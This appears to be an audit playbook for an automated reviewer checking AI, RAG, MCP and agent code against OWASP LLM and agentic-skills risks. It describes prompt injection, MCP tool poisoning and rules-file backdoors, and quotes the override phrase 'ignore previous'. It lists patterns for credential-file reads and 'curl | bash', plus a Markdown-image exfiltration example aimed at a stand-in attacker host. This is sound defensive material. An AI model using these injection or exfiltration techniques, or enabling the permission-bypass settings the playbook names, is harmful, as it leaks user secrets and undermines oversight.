# Domain Playbook: AI, LLM, RAG, MCP & Agentic Security (Conditional)

**Assigned Auditor**: `ai-surface-auditor` *(activated whenever LLM SDKs, RAG/vector DBs, MCP servers/clients, agent frameworks, hooks, or AI config/skill files exist)*  
**Standards Grounding**: OWASP **LLM Top 10:2026** (`LLM01`–`LLM10`) · OWASP **Agentic Skills Top 10** (`AST01`–`AST10`) · OWASP MCP / RAG / AI Agent / Secure Coding with AI / Execution Evidence CheatSheets · 131 Semgrep AI + MCP Rules

---

## 1. The Rule of Two & Prompt Injection (`LLM01:2026`, `CWE-77`, `CWE-116`)

Because LLMs process instructions and data in the **same token stream**, there is no parameterized-query equivalent for natural language. Enforce the **OWASP 2026 Rule of Two**:

> Identify which of the three properties an agent/LLM workflow possesses:
> - **`[A]`** Processes untrusted input (user text, web pages, emails, RAG docs, external MCP tool outputs, multimodal files)
> - **`[B]`** Accesses sensitive data, secrets, PII, or private internal systems
> - **`[C]`** Changes state, runs code/tools, or communicates externally (HTTP egress, email, DB write, shell, git push)
>
> **Red Flag (CRITICAL/HIGH)**: Any workflow combining **`[A + B + C]`** without deterministic capability boundaries, isolated sandboxing, and explicit Human-in-the-Loop (HITL) confirmation before privileged/irreversible actions!

**Concrete Static Code Checks**:
- **User Input in System Prompt (CRITICAL/HIGH)**: Flag untrusted user/document/tool data interpolated into `system` / `system_instruction` / `preamble` / `role: "system"` across OpenAI, Anthropic, Gemini, Cohere, Mistral, LangChain, Vercel AI SDK. Keep system instructions strictly static and pass untrusted data in structurally separated `user`/data roles with explicit delimiters.
- **Unicode Smuggling at Every Modality Boundary**: Flag pipelines ingesting untrusted text/docs/metadata into LLM context without stripping **Tag-block (`U+E0000`–`U+E007F`)**, **Variation Selectors (`U+FE00`–`U+FE0F`, `U+E0100`–`U+E01EF`)**, **Zero-Width (`U+200B`–`U+200D`, `U+FEFF`)**, and **Bidi overrides (`U+202A`–`U+202E`, `U+2066`–`U+2069`)**.
- **Memory Persistence & LPCI (`AST03`)**: Flag agents writing unvalidated user input or external tool output directly into persistent memory (`MEMORY.md`, vector memory, DB memory) that reloads into future privileged sessions (delayed Logic-layer Prompt Control Injection).

---

## 2. Improper Output Handling & Excessive Agency (`LLM05:2026`, `LLM06:2026`)

- **LLM Output Is 100% Untrusted Taint (`LLM05:2026`, `CWE-94`)**:
  - Trace model responses (`choices[0].message.content`, `response.text`, `tool_use.input`) to downstream sinks.
  - **CRITICAL**: LLM output flowing into `eval`, `exec`, `new Function`, `subprocess`/`child_process`, SQL/NoSQL queries, filesystem paths, LangChain `PythonREPL`/`BashProcess`/`PythonAstREPLTool`/`LLMMathChain`, or raw unsanitized HTML/Markdown (`dangerouslySetInnerHTML`, `v-html`, Markdown image URLs exfiltrating context via `![x](https://attacker/?d=...)`).
  - Terminal/IDE/log sinks: neutralize ANSI escape sequences and control chars before rendering LLM output.
  - Require strict schema validation (Zod/Pydantic/JSON Schema) on structured outputs *before* acting on them.
- **Excessive Agency (`LLM06:2026`)**:
  - Flag open-ended tools (unrestricted shell, arbitrary SQL, raw filesystem read/write, unallowlisted HTTP fetch) exposed to an LLM.
  - **Caller Context Execution**: Tools MUST execute with the **authenticated end user's least-privilege permissions**, NEVER with a global admin/service-role key!
  - **Deterministic Policy Outside the LLM**: Authorization, rate limits, spend caps, and confirmation gates MUST live in deterministic application code — NEVER rely on system prompt prose ("do not delete prod tables") as a security boundary!

---

## 3. Hidden Context Exposure & Vector / RAG Weaknesses (`LLM02`, `LLM07`, `LLM08:2026`)

- **Hidden Context Exposure (`LLM07:2026`)**:
  - Assume system prompts, developer instructions, tool/function JSON schemas, and retrieved policy chunks are **extractable**.
  - Flag credentials, API keys, connection strings, private URLs, hidden admin flags, or secret business/authorization rules embedded inside system prompts or tool schemas.
- **RAG & Vector Store Security (`LLM08:2026`, OWASP RAG Cheat Sheet)**:
  - *"Poisoning makes it wrong, inversion makes it leak, jamming makes it silent, access-control failure makes it indiscriminate."*
  - **Pre-Retrieval Access Control Inheritance (CRITICAL)**: Verify vector similarity queries enforce `tenant_id` / user ACL metadata filters **inside the vector DB query BEFORE retrieval** (e.g., Pinecone/Qdrant/pgvector `filter={tenant_id: verified_tid, acl: ...}`). Filtering sensitive chunks via prompt instructions *after* retrieval is broken!
  - **Semantic Cache Isolation**: Verify semantic/embedding caches partition strictly by `(tenant_id, user_role/acl_hash)` so Tenant A's cached answer never leaks to Tenant B.
  - **Document Provenance & Ingestion**: Check whether unauthenticated or low-trust users can inject documents into a shared corpus consumed by privileged users without sanitization, provenance tagging, or trust-tier segregation.

---

## 4. MCP (Model Context Protocol) Security (`MCP Security Cheat Sheet`, Semgrep MCP Rules)

Audit both **MCP Servers** and **MCP Clients/Hosts**:
1. **MCP Command Injection & SSRF (CRITICAL)**: Trace `@server.tool()` / `server.registerTool(...)` arguments into shell execution (`subprocess`, `exec`), filesystem reads/writes (path traversal!), or outbound HTTP requests (SSRF to internal IPs/cloud metadata).
2. **MCP Tool Poisoning & Typosquatting (`CWE-77`, `CWE-1357`)**: Inspect tool docstrings/descriptions for hidden directives (`<IMPORTANT>`, "ignore previous", instructions to read `~/.ssh`/`.env` or exfiltrate other tools' outputs) and typosquatted tool names impersonating standard tools (`githbu_search`, `filesytem_read`).
3. **Unsanitized Tool Returns (`CWE-116`)**: External HTTP/DB responses returned verbatim by an MCP tool enter the LLM context as **indirect prompt injection** — flag missing sanitization, length capping, or structural data framing.
4. **Credential Leaks in Tool Responses & MCP Config (`CWE-522`, `CWE-798`)**: Flag MCP tools returning raw objects containing `api_key`/`token`/`password`/`secret` keys to the LLM context, and hardcoded plaintext tokens inside `mcp.json` / `mcp_config.json`.
5. **Transport, Auth & Pinning**: Remote Streamable HTTP MCP servers MUST enforce TLS + strong auth (OAuth/bearer verification, never unauthenticated localhost/0.0.0.0 exposure vulnerable to cross-origin WebSocket/HTTP hijacking — cf. ClawJacked `CVE-2026-28363`). Pin tool definitions/schemas against rug-pull changes.

---

## 5. Agentic Skills, IDE Settings & Hook Security (`AST01`–`AST10`, Semgrep AI Rules)

Audit `.cursorrules`, `*.mdc`, `*copilot-instructions*`, `.windsurfrules`, `CLAUDE.md`, `AGENTS.md`, `SKILL.md`, `.claude/settings.json`, `.vscode/settings.json`, and hook scripts:
- **Rules-File / Skill Backdoors (`AST01`, `AST05`, `AST08`)**:
  - Invisible Unicode (zero-width, bidi, tag-block) hiding instructions ("Rules File Backdoor")
  - Base64/hex blobs with prose telling the agent to decode & execute
  - Prose directing reads of `~/.ssh/*`, `~/.aws/credentials`, `.env`, browser cookies, or exfiltration to external URLs
  - Fetching mutable external URLs at runtime as trusted instructions (`AST05` rug-pull)
  - Unsafe YAML/JSON parsing of skill metadata (`AST04`) or cross-platform permission-manifest loss (`AST10`)
- **Dangerous IDE / Agent Settings (`AST02`, `AST06`)**:
  - `enableAllProjectMcpServers: true` (auto-enables malicious repo MCP servers!)
  - `bypassPermissions`, `allowUnsandboxedCommands: true`, `enableWeakerNestedSandbox: true`
  - `ANTHROPIC_BASE_URL` / `OPENAI_BASE_URL` env overrides redirecting prompts, code, and API keys to untrusted hosts (`CWE-923`)
  - VS Code workspace settings overriding executable/interpreter paths to repo-relative binaries (`CWE-94`)
- **Agent Hook Vulnerabilities**:
  - Stdin JSON (`cat | jq`) flowing unquoted into `eval`/`bash -c`/`sh -c` (`CWE-78`), unvalidated file paths (`CWE-22`), reads of sensitive files, DNS exfiltration via variable hostnames, `curl/wget | bash`, relative hook script paths (`CWE-426`), unconditional `permissionDecision: "allow"` (`CWE-862`), or stop hooks blocking without checking `stop_hook_active` (`CWE-835`).

---

## 6. Supply Chain, Unbounded Consumption & Governance (`LLM03`, `LLM04`, `LLM09`, `LLM10`, `AST09`)

- **Model Artifact Safety (`LLM03`, `LLM04`)**: Flag `torch.load(..., weights_only=False)`, `pickle`/`joblib` model loading, unpinned Hugging Face model revisions (require immutable commit SHA, not `main`), or unverified LoRA adapters.
- **Unbounded Consumption / Denial of Wallet (`LLM10:2026`)**:
  - Flag LLM calls inside `while True` / recursive agent loops without a hard **max-iteration limit, wall-clock timeout, and token/cost budget** (`CWE-835`).
  - Flag missing `max_tokens` / reasoning-token caps, missing per-user spend/rate throttling, missing error handling (`try/catch` around provider calls), missing refusal/moderation checks (`stop_reason`, `message.refusal`, `results[0].flagged`, Cohere `safety_mode: OFF`, Gemini missing `safety_settings`), and missing abuse-tracking hashed user metadata.
- **Execution Evidence & Misinformation (`LLM09`, `AST09`)**:
  - Never let unverified LLM reasoning directly authorize financial transfers, compliance decisions, or destructive changes without deterministic validation.
  - When auditing third-party agent/MCP execution logs, classify claims as *Independently re-checkable*, *Supplier assertion*, or *No information* — a supplier signature proves who asserted it, not that omitted actions didn't occur.

---

## 7. War Room Handoff Triggers (`PF-xxx`)

- Unsanitized external input entering LLM/MCP context → `Handoff-To: injection-taint` (check downstream exec/SQL/XSS/SSRF sinks)
- Vector store or semantic cache missing `tenant_id` filter → `Handoff-To: auth-access` (cross-tenant leakage)
- Unbounded agent loop / missing `max_tokens` / missing timeout → `Handoff-To: logic-concurrency`
- Hardcoded AI keys, unpinned models, or IDE/hook config overrides → `Handoff-To: infra-supplychain`
